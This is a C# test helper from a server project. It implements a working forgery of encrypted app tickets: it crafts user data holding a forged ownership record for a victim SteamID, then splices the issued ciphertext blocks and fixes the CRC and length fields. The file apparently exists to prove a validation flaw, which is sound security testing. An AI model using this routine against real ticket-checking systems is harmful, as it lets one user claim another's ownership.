using System.Buffers.Binary;
using System.Security.Cryptography;

namespace SKYNET_server.Services;

/// <summary>
/// Test helper (self-check and VM harness only): the forgery found by the slice 1c validation. A client that chooses the user data of an
/// issued ticket puts a complete forged plaintext (ownership of another SteamID, authenticator, padding) at its start; the attacker keeps
/// the ciphertext blocks that cover it and fixes the outer CRC and lengths. Unkeyed CRC/SHA-1 cannot tell it from a real ticket.
/// </summary>
internal static class EncryptedAppTicketForgery
{
    /// <summary>The user data the attacker would send, and the forged ticket cut from <paramref name="issued"/>.</summary>
    public static byte[] ForgedUserData(ulong victim, uint appId, uint issueTime, uint validUntil)
    {
        using var forged = new MemoryStream();
        using var ownership = new MemoryStream();
        U32(ownership, 50);
        U32(ownership, 4);
        U64(ownership, victim);
        U32(ownership, appId);
        U32(ownership, 0);
        U32(ownership, 0);
        U32(ownership, 0);
        U32(ownership, issueTime);
        U32(ownership, validUntil);
        ownership.WriteByte(1);
        ownership.WriteByte(0);
        U32(ownership, appId);
        U32(ownership, 0);
        forged.Write(ownership.ToArray());
        U32(forged, 1);
        U32(forged, 20);
        forged.Write(SHA1.HashData(forged.ToArray()));
        U32(forged, 50);
        var plain = forged.ToArray();
        var pad = new byte[16 - plain.Length % 16];
        Array.Fill(pad, (byte)pad.Length);
        return [.. plain, .. pad];
    }

    /// <summary>Cuts the forged ticket out of a ticket issued with <see cref="ForgedUserData"/> as user data at the start of the plaintext.</summary>
    public static byte[] Cut(byte[] issued, byte[] userData)
    {
        var position = 0;
        uint Read()
        {
            uint value = 0;
            for (var shift = 0; ; shift += 7)
            {
                var b = issued[position++];
                value |= (uint)(b & 0x7F) << shift;
                if ((b & 0x80) == 0)
                {
                    return value;
                }
            }
        }

        for (var i = 0; i < 8; i++)
        {
            Read();
        }

        Read();
        var length = (int)Read();
        var kept = issued.AsSpan(position, 16 + userData.Length).ToArray();
        _ = length;
        var plainForged = userData[..^userData[^1]];
        var crc = ~plainForged.Aggregate(uint.MaxValue, (c, b) =>
        {
            c ^= b;
            for (var k = 0; k < 8; k++)
            {
                c = (c >> 1) ^ ((c & 1) != 0 ? 0xEDB88320u : 0);
            }

            return c;
        });
        using var output = new MemoryStream();
        void Varint(uint v)
        {
            while (v >= 0x80)
            {
                output.WriteByte((byte)(v | 0x80));
                v >>= 7;
            }

            output.WriteByte((byte)v);
        }

        Varint(1 << 3);
        Varint(1);
        Varint(2 << 3);
        Varint(crc);
        Varint(3 << 3);
        Varint(0);
        Varint(4 << 3);
        Varint(50);
        Varint(5 << 3 | 2);
        Varint((uint)kept.Length);
        output.Write(kept);
        return output.ToArray();
    }

    private static void U32(Stream s, uint v)
    {
        Span<byte> b = stackalloc byte[4];
        BinaryPrimitives.WriteUInt32LittleEndian(b, v);
        s.Write(b);
    }

    private static void U64(Stream s, ulong v)
    {
        Span<byte> b = stackalloc byte[8];
        BinaryPrimitives.WriteUInt64LittleEndian(b, v);
        s.Write(b);
    }
}
